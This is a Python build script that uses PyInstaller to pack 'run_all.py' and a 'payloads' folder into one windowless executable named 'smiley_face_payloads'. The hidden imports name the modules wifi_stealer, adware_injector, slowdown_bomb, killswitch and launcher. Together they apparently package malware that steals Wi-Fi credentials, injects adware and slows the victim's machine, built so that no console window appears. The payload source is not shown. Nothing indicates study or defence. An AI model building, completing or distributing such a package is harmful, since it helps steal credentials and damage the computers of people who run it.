import PyInstaller.__main__

args = [
    'run_all.py',
    '--onefile',
    '--noconsole',
    '--name', 'smiley_face_payloads',
    '--add-data', 'payloads;payloads',
    '--hidden-import', 'payloads.core_utils',
    '--hidden-import', 'payloads.killswitch',
    '--hidden-import', 'payloads.wifi_stealer',
    '--hidden-import', 'payloads.adware_injector',
    '--hidden-import', 'payloads.slowdown_bomb',
    '--hidden-import', 'payloads.launcher',
]

PyInstaller.__main__.run(args)
